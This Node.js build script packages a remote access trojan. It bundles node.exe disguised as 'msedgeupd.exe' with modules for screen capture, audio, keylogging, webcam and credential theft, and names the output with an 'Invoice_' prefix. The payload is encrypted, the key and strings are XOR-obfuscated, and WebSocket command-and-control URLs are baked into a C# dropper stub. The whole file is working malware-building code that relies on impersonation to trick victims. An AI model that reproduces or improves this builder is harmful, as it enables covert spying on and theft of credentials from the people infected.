'use strict';
const fs = require('fs'), path = require('path'), zlib = require('zlib'), crypto = require('crypto');
const NET = require('./net');

let cfg = {};
try { cfg = JSON.parse(fs.readFileSync('config.json', 'utf8')); } catch { cfg = {}; }
cfg.port = cfg.port || 5000;
cfg.node_name = cfg.node_name || 'msedgeupd.exe';
cfg.drop_dir = cfg.drop_dir || 'MicrosoftEdgeUpdate';
cfg.exe_prefix = cfg.exe_prefix || 'Invoice_';

if (!/^[^\\/:]+$/.test(cfg.drop_dir)) throw new Error('drop_dir must be a bare folder name, got: ' + cfg.drop_dir);
for (const f of ['stub.cs', 'app.manifest', 'node.exe', 'wsc.js'])
  if (!fs.existsSync(f)) throw new Error(f + ' missing');

const stub = fs.readFileSync('stub.cs', 'utf8');
for (const tag of ['MKO', 'KEYHERE', 'DIRHERE', 'EXEHERE', 'SCRHERE', 'WSURL', 'WSL'])
  if (!stub.includes(tag)) throw new Error('stub.cs is missing placeholder ' + tag + ' - you are on an old stub');

/* ---- hosts ---- */
const live = NET.all().map((o) => o.ip);
const prim = NET.primary();
if (cfg.host && !['auto', '127.0.0.1', 'localhost'].includes(cfg.host) && !live.includes(cfg.host)) {
  process.stderr.write('config host ' + cfg.host + ' is not a local iface -> using ' + prim + '\n');
  cfg.host = prim;
  try { fs.writeFileSync('config.json', JSON.stringify(cfg, null, 2)); } catch {}
}
const hosts = [];
if (cfg.host && !['auto', '127.0.0.1', 'localhost'].includes(cfg.host)) hosts.push(cfg.host);
hosts.push(prim);
for (const ip of live) hosts.push(ip);
const uniq = [...new Set(hosts.filter(Boolean))];
if (!uniq.length) uniq.push('127.0.0.1');

const urls = uniq.map((h) => 'ws://' + h + ':' + cfg.port + '/agent');
process.stderr.write('hosts: ' + uniq.join(', ') + '\n');
if (uniq.every((h) => h === '127.0.0.1'))
  throw new Error('only loopback detected - no LAN address to bake in');

const files = ['agent.js', 'wsc.js', 'screen.js', 'audio.js', 'keys.js', 'cam.js',
  'input.js', 'creds.js', 'printer.js'].filter(fs.existsSync);
if (files.length < 9) throw new Error('only ' + files.length + '/9 modules found, run from the project root');

files.unshift('node.exe');
if (fs.existsSync('ffmpeg.exe')) files.push('ffmpeg.exe');

const parts = [];
for (const f of files) {
  const name = Buffer.from(path.basename(f) === 'node.exe' ? cfg.node_name : path.basename(f), 'utf8');
  const data = fs.readFileSync(f);
  const l = Buffer.alloc(4); l.writeUInt32LE(name.length);
  const dl = Buffer.alloc(4); dl.writeUInt32LE(data.length);
  parts.push(l, name, dl, data);
}
const raw = Buffer.concat(parts);
process.stderr.write('packing ' + files.length + ' files, ' + (raw.length / 1048576).toFixed(1) + ' MB\n');

const def = zlib.deflateRawSync(raw, { level: 9 });
const mk = crypto.randomBytes(32);
const sub = (s) => crypto.createHmac('sha256', mk).update(s).digest();
const iv = crypto.randomBytes(16);
const c = crypto.createCipheriv('aes-256-cbc', sub('e'), iv);
const ct = Buffer.concat([c.update(def), c.final()]);
const mac = crypto.createHmac('sha256', sub('m')).update(ct).digest();

{
  const chk = crypto.createDecipheriv('aes-256-cbc', sub('e'), iv);
  const back = zlib.inflateRawSync(Buffer.concat([chk.update(ct), chk.final()]));
  if (Buffer.compare(back, raw) !== 0) throw new Error('payload round-trip mismatch');
}

fs.writeFileSync('payload.bin', Buffer.concat([iv, mac, ct]));
fs.writeFileSync('build.json', JSON.stringify({ mk: mk.toString('hex'), urls, files,
  size: raw.length, at: new Date().toISOString() }, null, 2));

const bx = (s, k) => [...Buffer.from(s, 'utf8')].map((b) => '0x' + (b ^ k).toString(16).padStart(2, '0')).join(',');
let src = stub;
for (const [tag, val] of [
  ['KEYHERE', [...mk].map((b) => '0x' + (b ^ 0xA5).toString(16).padStart(2, '0')).join(',')],
  ['DIRHERE', bx(cfg.drop_dir, 0x5c)],
  ['EXEHERE', bx(cfg.node_name, 0x5c)],
  ['SCRHERE', bx('agent.js', 0x5c)],
  ['WSURL', urls.join(',')]
]) src = src.split(tag).join(val);

fs.writeFileSync('stub.build.cs', src);
process.stderr.write('OK -> baked ' + urls.length + ' url(s), primary ' + urls[0] + '\n');